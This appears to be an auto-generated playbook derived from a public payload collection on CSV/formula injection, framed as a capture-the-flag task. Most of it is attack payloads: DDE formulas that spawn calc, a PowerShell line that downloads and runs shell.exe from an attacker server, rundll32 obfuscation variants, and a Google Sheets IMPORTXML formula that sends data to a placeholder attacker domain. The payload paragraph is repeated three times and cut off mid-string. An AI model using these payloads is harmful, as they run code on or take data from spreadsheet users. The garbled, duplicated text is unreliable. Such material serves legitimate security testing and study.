# CSV Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-375F94E93BA16BAA`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: CSV Injection/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CSV%20Injection/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

CSV Injection, also known as Formula Injection, is a security vulnerability that occurs when untrusted input is included in a CSV file. Any formula can be started with: Basic exploits with Dynamic Data Exchange. Spawn a calc DDE ("cmd";"/C calc";"!A0")A0 @SUM(1+1)*cmd|' /C calc'!A0 =2+5+cmd|' /C calc'!A0 =cmd|' /C calc'!'A1' PowerShell download and execute =cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0 Prefix obfuscation and command chaining =AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A =cmd|'/c calc.exe'!A*cmd|'/c calc.exe'!A = cmd|'/c calc.exe'!A Using rundll32 instead of cmd =rundll32|'URL.dll,OpenURL calc.exe'!A =rundll321234567890abcdefghijklmnopqrstuvwxyz|'URL.dll,Open

## Concept

CSV Injection, also known as Formula Injection, is a security vulnerability that occurs when untrusted input is included in a CSV file. Any formula can be started with: Basic exploits with Dynamic Data Exchange. Spawn a calc DDE ("cmd";"/C calc";"!A0")A0 @SUM(1+1)*cmd|' /C calc'!A0 =2+5+cmd|' /C calc'!A0 =cmd|' /C calc'!'A1' PowerShell download and execute =cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0 Prefix obfuscation and command chaining =AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A =cmd|'/c calc.exe'!A*cmd|'/c calc.exe'!A = cmd|'/c calc.exe'!A Using rundll32 instead of cmd =rundll32|'URL.dll,OpenURL calc.exe'!A =rundll321234567890abcdefghijklmnopqrstuvwxyz|'URL.dll,Open

## Objective

Reproduce the documented solution for CSV Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Methodology
- Google Sheets

## Tools

wget, file

## Phases

### analysis: Methodology

CSV Injection, also known as Formula Injection, is a security vulnerability that occurs when untrusted input is included in a CSV file. Any formula can be started with: Basic exploits with Dynamic Data Exchange. Spawn a calc DDE ("cmd";"/C calc";"!A0")A0 @SUM(1+1)*cmd|' /C calc'!A0 =2+5+cmd|' /C calc'!A0 =cmd|' /C calc'!'A1' PowerShell download and execute =cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0 Prefix obfuscation and command chaining =AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c cal

**Expected:** =
+
–
@

### analysis: Google Sheets

Google Sheets allows some additional formulas that are able to fetch remote URLs: IMPORTXML(url, xpath_query, locale) IMPORTRANGE(spreadsheet_url, range_string) IMPORTHTML(url, query, index) IMPORTFEED(url, [query], [headers], [num_items]) IMPORTDATA(url) So one can test blind formula injection or a potential for data exfiltration with: Note: an alert will warn the user a formula is trying to contact an external resource and ask for authorization.

**Expected:** =IMPORTXML("http://[ATTACKER.DOMAIN.TLD]/csv", "//a/@href")

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `CSV Injection/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CSV%20Injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
